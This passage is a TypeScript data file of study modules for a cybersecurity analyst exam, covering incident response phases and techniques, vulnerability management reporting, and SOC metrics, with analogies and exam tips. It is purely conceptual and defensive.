        examTip:
          "Writing the IR plan, building playbooks, training, and buying tools = Preparation. If a team is confused during an incident about who decides what, the failure is in preparation (roles and plans were not defined or practiced).",
      },
      {
        heading: "Phase 2: Detection",
        explain:
          "Noticing that something may be wrong, from alerts, users, or intelligence.",
        points: [
          "Sources: SIEM alerts, EDR, IDS/IPS, user reports, threat intelligence, and outside notification.",
          "Result: A suspected event that moves into analysis. Not every event is an incident.",
          "Quality: Tuned alerts reduce false positives and speed up detection.",
        ],
        remember:
          "The smoke alarm goes off. You know something might be burning, but you do not yet know if it is toast or a house fire.",
        examTip:
          "An alert from the SIEM or a user reporting a strange email = Detection. An event is something observable; it becomes an incident when it threatens confidentiality, integrity, or availability or violates policy. Detection hands over to analysis.",
      },
      {
        heading: "Phase 3: Analysis",
        explain:
          "Working out what really happened, how serious it is, and what is affected, so the right response can be chosen.",
        points: [
          "Validate: Decide whether it is a true positive or a false positive.",
          "Scope: Which systems, accounts, and data are involved.",
          "Severity and impact: Business effect, data sensitivity, and urgency.",
          "Timeline and cause: How and when it started and what the attacker did.",
        ],
        remember:
          "The fire inspector walks in: is it real, how big is it, which rooms are involved, and how did it start? You cannot fight a fire you do not understand.",
        examTip:
          "Determining the scope, root cause, affected systems, and severity = Analysis. Confirm it is a true positive before containment. Preserve evidence as you analyze so you do not destroy it.",
      },
      {
        heading: "Phase 4: Containment",
        explain:
          "Stop the incident from spreading and causing more harm, without destroying evidence.",
        points: [
          "Short-term containment: Quick actions such as isolating a host, disabling an account, blocking an IP, or segmenting a network.",
          "Long-term containment: Temporary fixes that keep the business running while the cause is removed.",
          "Evidence: Preserve volatile data (memory) before powering a system off.",
          "Trade-off: Containment may affect operations, so weigh business impact.",
        ],
        remember:
          "Closing the fire doors to stop the blaze spreading to other rooms. You are not putting the fire out yet and you are not rebuilding, just stopping it from growing.",
        examTip:
          "Isolate the infected host or disable the compromised account = Containment. Do not wipe or reimage before evidence is collected. Containment comes BEFORE eradication: stop the spread first, then remove the cause. Isolating by network (EDR isolate) keeps the system powered on and preserves memory.",
      },
      {
        heading: "Phase 5: Eradication",
        explain:
          "Remove the root cause and everything the attacker left behind.",
        points: [
          "Remove: Malware, backdoors, malicious accounts, and persistence mechanisms.",
          "Fix: Patch the exploited vulnerability, reset credentials, and close the entry point.",
          "Rebuild: Reimage systems that cannot be trusted.",
          "Confirm: Check that nothing of the attacker remains.",
        ],
        remember:
          "After the fire is contained, you remove every smoldering ember and the faulty wire that started it. If one ember stays, the fire comes back.",
        examTip:
          "Deleting malware, removing a backdoor account, patching the entry point, or reimaging = Eradication. Eradication without fixing the root cause allows reinfection. Reset all credentials the attacker may have touched.",
      },
      {
        heading: "Phase 6: Recovery",
        explain:
          "Return systems to normal operation safely and confirm they are secure.",
        points: [
          "Restore: Bring systems and data back from clean backups.",
          "Verify: Test that systems work and are clean before reconnecting.",
          "Monitor: Watch closely for signs of the attacker returning.",
          "Reconnect: Return systems to production in a planned order, starting with the most critical.",
        ],
        remember:
          "Moving back into the repaired house: check the wiring, bring the furniture back in a planned order, and keep a smoke detector close by for the first few weeks.",
        examTip:
          "Restoring from clean backups, validating, and returning to production = Recovery. A backup taken after the infection may be infected, so use a known-good point. Increased monitoring after recovery is expected.",
      },
      {
        heading: "Phase 7: Post-Incident Activity",
        explain:
          "Learn from the incident so the next one is handled better or prevented.",
        points: [
          "Lessons learned meeting: Review what happened, what worked, and what did not, ideally within days of closure.",
          "Root cause analysis: Identify the underlying cause, not just the symptom.",
          "Documentation: Final report and updated evidence records.",
          "Improvement: Update plans, playbooks, controls, and training.",
        ],
        remember:
          "A football team watches the game film after the match. The aim is a better game plan next time, not blaming a player.",
        examTip:
          "Lessons learned, RCA, after-action report, and updating the plan = Post-incident. Phase order to memorize: Preparation, Detection, Analysis, Containment, Eradication, Recovery, Post-incident. Questions give a scenario action and ask for the phase, so match the action: isolate = containment, remove malware = eradication, restore = recovery.",
      },
    ],
  },
  {
    id: "domain-3-3",
    title: "Incident Response Techniques",
    domain: "Domain 3.0",
    domainName: "Incident Response and Management",
    module: "3.3",
    moduleName: "Incident Response Techniques",
    description:
      "Incident response and communication plans, playbooks, roles, training, log management, triage, evidence handling, containment, recovery, and root cause analysis.",
    lastUpdated: "2026-10-19",
    access: "Premium",
    icon: Search,
    estimatedTime: "110 minutes",
    sections: [
      {
        heading: "Developing Plans",
        explain:
          "Plans are written and approved before an incident so nobody improvises under pressure.",
        points: [
          "Incident response plan: The master document that describes how the organization prepares for, detects, responds to, and recovers from incidents, including roles and authority.",
          "Communication plan: Defines who is told what, by whom, through which channel, and when. It covers staff, management, customers, vendors, legal, and regulators.",
        ],
        remember:
          "The IR plan is the master procedure for fighting the fire. The communication plan is the list of who gets the phone call, and what you are allowed to say to them.",
        examTip:
          "'Notify stakeholders, executives, regulators, or customers' = communication plan. 'Procedures for handling an incident from detection to recovery' = incident response plan. Both must be written and tested BEFORE an incident.",
      },
      {
        heading: "Creating Playbooks and Defining Roles",
        explain:
          "Playbooks give repeatable steps. Roles make sure someone owns each decision.",
        points: [
          "Playbook: Step-by-step procedures for one type of incident (phishing, ransomware, data breach), with decision points and who does what.",
          "Defining roles: Assigning responsibilities and authority, for example incident commander, analysts, communications lead, legal, and system owners.",
          "Result: Faster, consistent response and fewer arguments during a crisis.",
        ],
        remember:
          "A film set: the playbook is the script for one scene, and roles say who plays which part and who the director is. When the cameras roll, everyone already knows their lines.",
        examTip:
          "'What should the responder do for a ransomware incident?' = playbook. 'Who has authority to disconnect a production server?' = defined roles. If two teams duplicate work or nobody decides, the roles were not defined.",
      },
      {
        heading: "Performing Training",
        explain:
          "Plans only work if people have practiced them.",
        points: [
          "Tabletop exercise: A discussion-based walkthrough of a simulated incident around a table. Low cost and low risk.",
          "Simulation: A hands-on exercise in a controlled environment where responders use real tools and procedures on realistic scenarios.",
          "Output: Gaps found in plans, roles, and tools, which feed back into preparation.",
        ],
        remember:
          "Tabletop is talking through the fire drill on paper. Simulation is actually running down the stairs with the alarm sounding. Both find problems before a real fire.",
        examTip:
          "'Discussion-based' or 'walk through a scenario' = tabletop. 'Hands-on practice with real tools' = simulation. A tabletop can include executives and legal; a simulation tests technical skills and tools.",
      },
      {
        heading: "Log Management",
        explain:
          "Logs are how you reconstruct what happened. Collecting, correlating, and enriching them turns raw lines into answers.",
        points: [
          "Log collection: Gathering logs from systems, applications, devices, and security tools centrally.",
          "Log correlation: Connecting related events from different sources to reveal an attack pattern.",
          "Log augmentation and enrichment: Adding context such as GEO-IP, reputation, asset owner, or threat intelligence to make events easier to judge.",
        ],
        remember:
          "A detective collects every witness statement (collection), compares them to find the contradictions (correlation), and then looks up each witness's background (enrichment).",
        examTip:
          "Gathering raw logs = collection. Connecting events across systems = correlation. Adding GEO-IP or threat intel to an event = augmentation and enrichment. A gap in logs from one system is a blind spot; check that the source is being ingested and time-synced.",
      },
      {
        heading: "Alerts, Triage, and Prioritization",
        explain:
          "Teams get far more alerts than they can investigate. Triage sorts them so the most serious get attention first.",
        points: [
          "Alerts and notifications: Messages from tools that something suspicious may have happened.",
          "Triage: Quickly assessing and categorizing incidents by urgency, severity, and business impact.",
          "Establishment of a timeline: Building a chronological sequence of events to understand how the incident unfolded.",
          "Determining severity and impact: Evaluating how serious it is and what systems, data, and operations are affected.",
          "Prioritization: Ranking incidents by risk, impact, and urgency so the most critical are worked first.",
        ],
        remember:
          "An emergency room. Alerts are patients arriving. Triage decides who is sickest. The timeline shows how the injury happened. Severity tells you how bad it is. Prioritization says who is treated first.",
        examTip:
          "Multiple incidents at once and limited staff = triage and prioritization. 'When did it start and what happened next?' = timeline (needs synchronized logs). 'Which data and systems were exposed?' = determining severity and impact. A server with regulated customer data under active attack outranks a test machine with malware.",
      },
      {
        heading: "Evidence Gathering",
        explain:
          "Evidence must be collected so it is trustworthy and, if needed, acceptable in court.",
        points: [
          "Chain of custody: Documentation of who collected, handled, stored, and transferred evidence, with dates and times, from collection to disposal.",
          "Data integrity validation: Proving evidence was not changed, usually by hashing the original and each copy and comparing the hashes.",
          "Preservation: Protecting evidence in its original state. Work on forensic copies (disk images) and use write blockers so the original is not modified.",
          "Legal hold: A requirement to preserve relevant data, and stop normal deletion, because of actual or expected legal action.",
          "Order of volatility: Collect the most fragile data first: CPU registers and cache, then RAM (memory), swap, disk, remote logs, and finally backups and archives.",
        ],
        remember:
          "A crime scene. Tape it off and write down everyone who enters (chain of custody). Photograph and fingerprint it before touching (hashing). Collect ice cream before the rocks: the melting things first (volatility).",
        examTip:
          "'Who handled the evidence?' = chain of custody. 'Prove the image matches the original' = hash comparison (integrity validation). 'Do not alter the original' = preservation, write blocker, work on a copy. 'Lawsuit expected, do not delete the emails' = legal hold. Memory before disk because memory disappears at shutdown.",
      },
      {
        heading: "Containment and Escalation",
        explain:
          "Stop the spread quickly and bring in the right people when the issue is beyond your authority or skill.",
        points: [
          "Isolating affected targets: Separating compromised devices, accounts, or network segments from the rest of the environment. Methods include EDR isolation, VLAN changes, and disabling accounts.",
          "Escalation: Passing the incident to higher-level staff or specialist teams when more authority, skill, or resources are needed, or when severity thresholds are met.",
        ],
        remember:
          "Isolation builds a firewall around the problem room. Escalation is calling in the fire brigade, or the building owner, when the fire is bigger than you can handle.",
        examTip:
          "Compromised host that must keep evidence intact = isolate from the network but keep it powered on. A decision that needs executive approval, legal exposure, or a skill the team lacks = escalate. Follow the escalation thresholds in the plan.",
      },
      {
        heading: "Recovery Activities",
        explain:
          "Return to normal operation only when you are sure the problem is fixed and the systems are clean.",
        points: [
          "Remediation and verification: Fix the identified issues, then confirm by testing or rescanning that the fix worked.",
          "Release from isolation: Reconnect a cleaned system to production only after it is confirmed secure.",
          "Performing restoration: Return systems, services, and data to normal operation, usually from clean backups, in priority order.",
        ],
        remember:
          "Fix it, prove it is fixed, let it back in, then switch the lights on. Never let a patient out of quarantine before the test comes back clean.",
        examTip:
          "'Fixing the vulnerability' = remediation. 'Testing or rescanning to confirm' = verification. 'Reconnecting a cleaned system' = release from isolation. 'Resuming normal service from backups' = restoration. Verification comes before release.",
      },
      {
        heading: "Post-Incident Activities",
        explain:
          "Find out why it really happened and change something so it does not happen again.",
        points: [
          "Root cause analysis (RCA): Finding the underlying cause of the incident, not just the symptom (for example, an unpatched server and no segmentation, not just 'malware').",
          "Corrective action development: Creating and tracking improvements to controls, processes, and training based on lessons learned.",
        ],
        remember:
          "A doctor who treats a fever and also finds the infection that caused it. RCA finds the infection. Corrective actions are the treatment plan so it does not return.",
        examTip:
          "'Why did this happen?' or 'what allowed the attack?' = RCA. 'How do we prevent it next time?' = corrective action development. Symptom answers (the user clicked a link) are weaker than root cause answers (no email filtering or training).",
      },
    ],
  },
  // ===================== DOMAIN 4.0 REPORTING AND COMMUNICATION (16%) =====================
  {
    id: "domain-4-1",
    title: "Vulnerability Management Reporting and Communication",
    domain: "Domain 4.0",
    domainName: "Reporting and Communication",
    module: "4.1",
    moduleName: "Vulnerability Management Reporting",
    description:
      "Vulnerability scan reports, compliance findings, risk scorecards, action plans, inhibitors to remediation, stakeholder communication, and vulnerability management KPIs such as trends, top risks, and SLAs.",
    lastUpdated: "2026-10-19",
    access: "Free",
    icon: FileText,
    estimatedTime: "90 minutes",
    sections: [
      {
        heading: "Vulnerability Management Report Types",
        explain:
          "Different readers need different reports. Choosing the right report for the audience is what the exam tests.",
        points: [
          "Vulnerability scan report: Technical output from a scan listing each weakness, the affected host, severity, and suggested fix. Used by security and IT teams to prioritize and track remediation.",
          "Compliance findings: Results showing whether the organization meets a regulation or standard (PCI DSS, HIPAA, ISO) and where the gaps are. Used by auditors, compliance, and management.",
          "Risk scorecard: A short summary, often red, amber, and green, that rates risk by area or system. Used by executives to see posture and decide on resources.",
          "Action plan: Documented steps to fix the findings, including who is responsible, what must be done, and by when.",
        ],
        remember:
          "A doctor reports differently to three people. The patient's lab results (scan report) are detailed. The insurer gets a checklist of rules met or missed (compliance findings). The hospital board gets a one-page health summary (risk scorecard). The treatment plan says who does what and when (action plan).",
        examTip:
          "Technical list of findings per host for the patching team = scan report. Gaps against PCI DSS, HIPAA, or ISO for auditors = compliance findings. One-page red, amber, green view for executives = risk scorecard. 'Who fixes what, by when?' = action plan. Scan report = detail, scorecard = summary, compliance findings = gaps against a standard, action plan = the work.",
      },
      {
        heading: "Action Plans: Escalation and Dependencies",
        explain:
          "An action plan must account for when to escalate and what else depends on the system being fixed.",
        points: [
          "Escalation: Raising unresolved or critical vulnerabilities to higher management or specialized teams so they get attention and resources, especially when an SLA deadline is missed or a fix is blocked.",
          "Dependencies: Systems, applications, or processes that rely on each other. Patching one component can break another that depends on it, so dependencies must be mapped first.",
          "Planning: Use change windows, test the patch first, prepare a rollback, and tell affected owners in advance.",
        ],
        remember:
          "Fixing a bridge that many roads connect to. You check which roads depend on it, schedule the closure for a quiet night, and call the mayor if the repair crew is stuck. Fixing without checking dependencies is how you shut down the whole town.",
        examTip:
          "A critical flaw is not fixed by its SLA deadline = escalate to management. A patch would take down an app that depends on the server = check dependencies, use a change window, test first, and add compensating controls meanwhile. Patching a database without checking which applications use it is the classic 'what went wrong' scenario.",
      },
      {
        heading: "Inhibitors to Remediation",
        explain:
          "Many things can delay a fix. Recognizing each one tells you what to do next, which is usually a documented exception plus compensating controls.",
        points: [
          "Contractual agreements: A contract or SLA with a vendor or customer restricts changes, or requires vendor approval first.",
          "Organizational governance: Internal policies and approval boards (such as a change advisory board) must approve changes. It gives oversight but can slow action.",
          "Business process interruption: Applying the fix requires downtime that disrupts critical operations (for example a 24/7 service).",
          "Degrading functionality: The patch slows the system or removes a feature the business needs.",
          "Legacy systems: Old or end-of-life systems that no longer get vendor patches.",
          "Proprietary systems: Custom or vendor-locked systems that only the vendor can change.",
          "Patch availability: The vendor has not yet released a fix.",
        ],
        remember:
          "Why the mechanic cannot fix your car today: the warranty forbids anyone but the dealer (contract), the shop manager must approve the job (governance), you need the car for work (interruption), the repair would make it slower (degrading), the parts are no longer made (legacy), only the maker can open the engine (proprietary), the part has not arrived yet (patch availability).",
        examTip:
          "Vendor contract says only the vendor may modify the system = contractual agreement. Change needs committee approval = organizational governance. Fix needs downtime on a 24/7 service = business process interruption. Patch breaks a feature or slows the app = degrading functionality. End-of-life OS = legacy system. Custom or vendor-locked appliance = proprietary system. No vendor fix exists yet = patch availability. Interruption is about DOWNTIME; degrading is about reduced performance or lost features. When blocked, the usual answer is a documented exception plus compensating controls (see Module 2.3).",
      },
      {
        heading: "Stakeholder Identification and Communication",
        explain:
          "Each stakeholder needs different detail. Effective communication gives each audience what they need to act.",
        points: [
          "Stakeholder identification: Deciding who needs vulnerability information, such as system owners, IT operations, developers, executives, auditors, and customers.",
          "System owners and IT operations: Need the list of what to fix and when, with patch details.",
          "Executives: Need risk, trends, top risks, and decisions required, without technical noise.",
          "Auditors and compliance: Need evidence of compliance and the status of gaps.",
        ],
        remember:
          "Same facts, different detail for each audience. The mechanic needs the part number, the owner needs the price and the time, the insurer needs the cause. A report that suits everyone usually helps no one.",
        examTip:
          "A question asking which report or level of detail goes to which person is testing audience. Technical detail goes to the people who fix; summaries, risk, and trends go to management; evidence goes to auditors. Reporting regularly and to the right people is part of governance.",
      },
      {
        heading: "Metrics, KPIs, Trends, Top Risks, and SLAs",
        explain:
          "Numbers show whether the vulnerability program is improving and help justify decisions.",
        points: [
          "Metrics and KPIs: Measures of program performance, such as open vulnerabilities by severity, percent of assets scanned, SLA compliance, patch coverage, and mean time to remediate.",
          "Trends: How the numbers change over time. A falling count of critical findings is good; the same vulnerabilities reappearing signals a process problem.",
          "Top risks: The few most critical vulnerabilities or risk areas that need attention first. Executives want these, not a full scan dump.",
          "Service-level agreement (SLA): A defined time to fix vulnerabilities by severity, for example Critical in 7 days and High in 30. An SLA is an agreement, often with consequences; an SLO (Module 2.4) is the internal measurable target.",
        ],
        remember:
          "A fitness tracker. KPIs are your steps and heart rate, trends show whether you are improving week by week, top risks are the two things the doctor tells you to fix first, and the SLA is the deadline in the treatment contract.",
        examTip:
          "Number of critical findings going down month over month = positive trend. The same vulnerabilities reappearing after patching = configuration or patch management problem. 'Percent of critical vulnerabilities fixed within the agreed time' = SLA compliance. Executives want top risks and trends, not raw scan output.",
      },
    ],
  },
  {
    id: "domain-4-2",
    title: "Security Operations and Incident Response Reporting and Communication",
    domain: "Domain 4.0",
    domainName: "Reporting and Communication",
    module: "4.2",
    moduleName: "Incident Response Reporting",
    description:
      "Incident declaration and escalation, executive summaries, communication plans and stakeholders, operational security awareness, post-incident reporting, shift handover, internal threat intelligence reports, and SOC metrics.",
    lastUpdated: "2026-10-19",
    access: "Free",
    icon: BarChart3,
    estimatedTime: "100 minutes",
    sections: [
      {
        heading: "Incident Declaration and Escalation",
        explain:
          "Formally declaring an incident starts the official response and makes sure the right people are involved.",
        points: [
          "Event vs incident: An event is any observable occurrence. An incident is an event that harms, or threatens to harm, confidentiality, integrity, or availability, or that violates policy.",
          "Incident declaration: The formal decision that an incident exists. It activates the incident response plan, assigns an owner, and starts the clock for notification duties.",
          "Escalation: Notifying and involving higher-level management or specialists according to severity and the plan.",
        ],
        remember:
          "A smoke alarm is an event. When the fire marshal says 'this is a fire' and calls the brigade, that is the declaration. Declaring an incident is what turns on the sprinklers, the phone tree, and the paperwork.",
        examTip:
          "Something suspicious happened but impact is unknown = event, keep analyzing. Confirmed impact on data or availability = declare an incident and follow the plan. High severity or regulated data involved = escalate to leadership and legal. Delay in declaring can cost you legal notification deadlines.",
      },
      {
        heading: "Executive Summary and Communication Plan",
        explain:
          "Management needs the essentials quickly, and every incident needs a pre-agreed way to share information.",
        points: [
          "Executive summary: A short, non-technical overview of what happened, the impact, current status, actions taken, and decisions needed.",
          "Communication plan: A written plan, made before an incident, that sets who is informed, by whom, through which channel, how often, and with what message.",
          "Consistent messaging: One approved source of truth prevents rumors and conflicting statements.",
        ],
        remember:
          "A news flash for the boss: headline first, then impact, then what we are doing, then what we need from you. The communication plan is the contact list and script prepared before the storm.",
        examTip:
          "A summary for the CEO or board = executive summary (short, plain language, impact and decisions, no packet captures). 'Who is told what, and when?' = communication plan, prepared beforehand. Technical details belong in the technical report for responders.",
      },
      {
        heading: "Incident Communication Stakeholders",
        explain:
          "Each group has a different role and different legal duties in an incident.",
        points: [
          "Stakeholder identification: Working out who must be informed or consulted for this incident.",
          "Legal team: Advises on legal duties, liability, contracts, and notification rules, and can protect sensitive discussions through attorney-client privilege.",
          "Public relations: Manages external messaging to protect reputation and trust.",
          "Regulatory reporting agencies: Government or industry bodies that may require notice of a breach within a set time (for example GDPR requires notifying the authority within 72 hours in many cases). Always check the current rules that apply.",
          "Law enforcement: May investigate crimes and help with evidence and attribution. Involving them can affect how evidence must be handled.",
          "Customers: People or organizations whose data or service is affected and who may need notice so they can protect themselves.",
        ],
        remember:
          "A burglary at a bank: the lawyer says what the bank must legally do, the PR person writes what to tell the public, the regulator needs a report by a deadline, the police investigate the crime, and customers need to know whether their money is safe.",
        examTip:
          "Legal duties, privilege, or liability = legal team (involve them early). Press statements and brand reputation = public relations. Breach notification deadlines = regulatory reporting agencies. Criminal activity, evidence, or attribution = law enforcement. Customers whose data was exposed = customer notification. Technical details go to responders, not to PR or customers.",
      },
      {
        heading: "Operational Security Awareness and Communication Channels",
        explain:
          "During an incident, how you communicate matters as much as what you say. An attacker may be reading your email.",
        points: [
          "Operational security awareness: Handling incident information on a need-to-know basis and making sure staff know what they may and may not share.",
          "Communication channels: The methods used to share information, such as ticketing systems, secure messaging, and phone bridges.",
          "Out-of-band communication: Using a channel that does not depend on the possibly compromised systems, such as a phone call when email may be compromised.",
          "Rule: Do not discuss incident details on public or unapproved channels, and do not alert the attacker.",
        ],
        remember:
          "If you think a burglar is inside the house, you do not shout your plan through the open window or write it on the front door. You whisper to the people who need to know, using a phone line the burglar cannot hear.",
        examTip:
          "Email may be compromised, so use a phone bridge or secure messenger = out-of-band communication. Share details only with those who need them = need-to-know. One spokesperson for outside questions = consistent messaging. Posting incident details in a public chat or social media = poor operational security.",
      },
      {
        heading: "Post-Incident Reporting",
        explain:
          "After the incident, three related products capture what happened, why, and what changes.",
        points: [
          "After action report: A formal document that reviews the incident and the response: what happened, what was done, what worked, and what did not.",
          "Lessons learned: The improvements the organization decides to make based on the incident, such as new controls, updated playbooks, or more training.",
          "Root cause analysis (RCA): The investigation into WHY the incident occurred. It is performed during post-incident activity (Module 3.3) and recorded in the after action report.",
          "Approach: Blameless review focuses on fixing processes, not blaming people.",
        ],
        remember:
          "A football match review. The after action report is the match report (what happened). Lessons learned are the changes to training next week. RCA is the analysis of why the goal was conceded.",
        examTip:
          "'What happened and how did we respond?' = after action report. 'What will we do differently?' = lessons learned. 'Why did it happen in the first place?' = root cause analysis. A weak answer blames an employee; a strong answer fixes the control or process that allowed it.",
      },
      {
        heading: "Shift and Incident Handover",
        explain:
          "SOCs run around the clock. A good handover keeps work moving when people change.",
        points: [
          "Shift or incident handover: Transferring the status of open incidents and ongoing work from one analyst or shift to the next.",
          "What to include: Open incidents and their status, actions already taken, pending tasks, evidence and chain-of-custody notes, key contacts, and escalations in progress.",
          "Goal: The new shift neither repeats work nor misses open actions.",
        ],
        remember:
          "A nurse changing shifts tells the next nurse each patient's condition, what medicine was given, and what is due next. Without it, a patient gets a double dose or none.",
        examTip:
          "An analyst leaves for the day with an investigation half done = shift handover. Missing details cause duplicated effort or missed deadlines. A documented, consistent handover is part of standardizing operations (Module 1.5).",
      },
      {
        heading: "Internal Threat Intelligence Report",
        explain:
          "A threat report is useful only if it matches your organization. Tailoring turns generic news into action.",
        points: [
          "Internal threat intelligence report: Summarizes current threats, attack trends, and security concerns affecting the organization, based on its own incidents and external intelligence.",
          "Tailored to organization and environment: Focuses on threats relevant to your industry, technology, and past incidents, and recommends actions.",
          "Contrast: A generic feed lists everything. A tailored report prioritizes what matters to you.",
        ],
        remember:
          "A weather report for your town only, not for the whole world. It says 'bring an umbrella, the river near your house will flood', not 'it is raining somewhere'.",
        examTip:
          "A report on a Linux-only threat is low relevance for a Windows-only company (this links to Relevance in Module 1.4). 'Customized for our industry and environment' = tailored internal threat intelligence report. It should end with recommended actions, not just a list of threats.",
      },
      {
        heading: "Security Operations Metrics and KPIs",
        explain:
          "These numbers show how fast and how accurately the SOC works. Two metrics share the abbreviation MTTR, so read definitions carefully.",
        points: [
          "Alert volume: Number of alerts in a period. It shows workload. A sudden spike can mean an attack or a noisy rule; a sudden drop can mean logging stopped.",
          "False-positive rate: Percent of alerts that were not real threats. Lower is better and saves analyst time.",
          "True-positive rate: Percent of alerts that were real threats. Higher shows better detection quality.",
          "Mean time to detect (MTTD): Average time from the attack starting to detection. Lower is better.",
          "Mean time to respond (MTTRespond): Average time from detection to the start of containment and response. Lower is better.",
          "Mean time to remediate (MTTRemediate): Average time to completely remove the root cause. Lower is better.",
          "Mean time to close (MTTC): Average time to fully resolve and close incidents or tickets.",
          "Phishing campaign click rate: Percent of users who clicked a simulated phishing link. A falling rate shows training is working. Also track how many users reported the phish.",
        ],
        remember:
          "Timeline of one incident: attack starts, DETECT (MTTD), RESPOND and contain (MTTRespond), REMEDIATE the root cause (MTTRemediate), CLOSE the ticket (MTTC). Lower is better for all four. Think of a smoke alarm: how fast it rings, how fast the brigade arrives, how fast the cause is fixed, how fast the paperwork is done.",
        examTip:
          "'Time from attack to alert' = MTTD. 'Time to contain' = respond. 'Time to eliminate the root cause' = remediate. 'Time until the ticket is closed' = MTTC. Percent of alerts that were real = true-positive rate. Percent of staff who clicked the simulated phish = click rate (should fall after training). If a question just says 'MTTR', read the definition in the question to see whether it means respond or remediate.",
      },
    ],
  },

];

export interface SubSection {
  id: string;
  title: string;
  content: string;
}

export interface Section {
  id: string;
  title: string;
  subsections: SubSection[];
}

export interface HighlightedText {
  id: string;
  text: string;
  color: string;
}

export interface DetailedStudyNote {
  id: string;
  title: string;
  category: string;
  difficulty: "Beginner" | "Intermediate" | "Advanced";
  description: string;
  estimatedTime: string;
  icon: LucideIcon;
  keyConceptsSummary: string;
  sections: Section[];
}

export const exam: DetailedStudyNote[] = [];
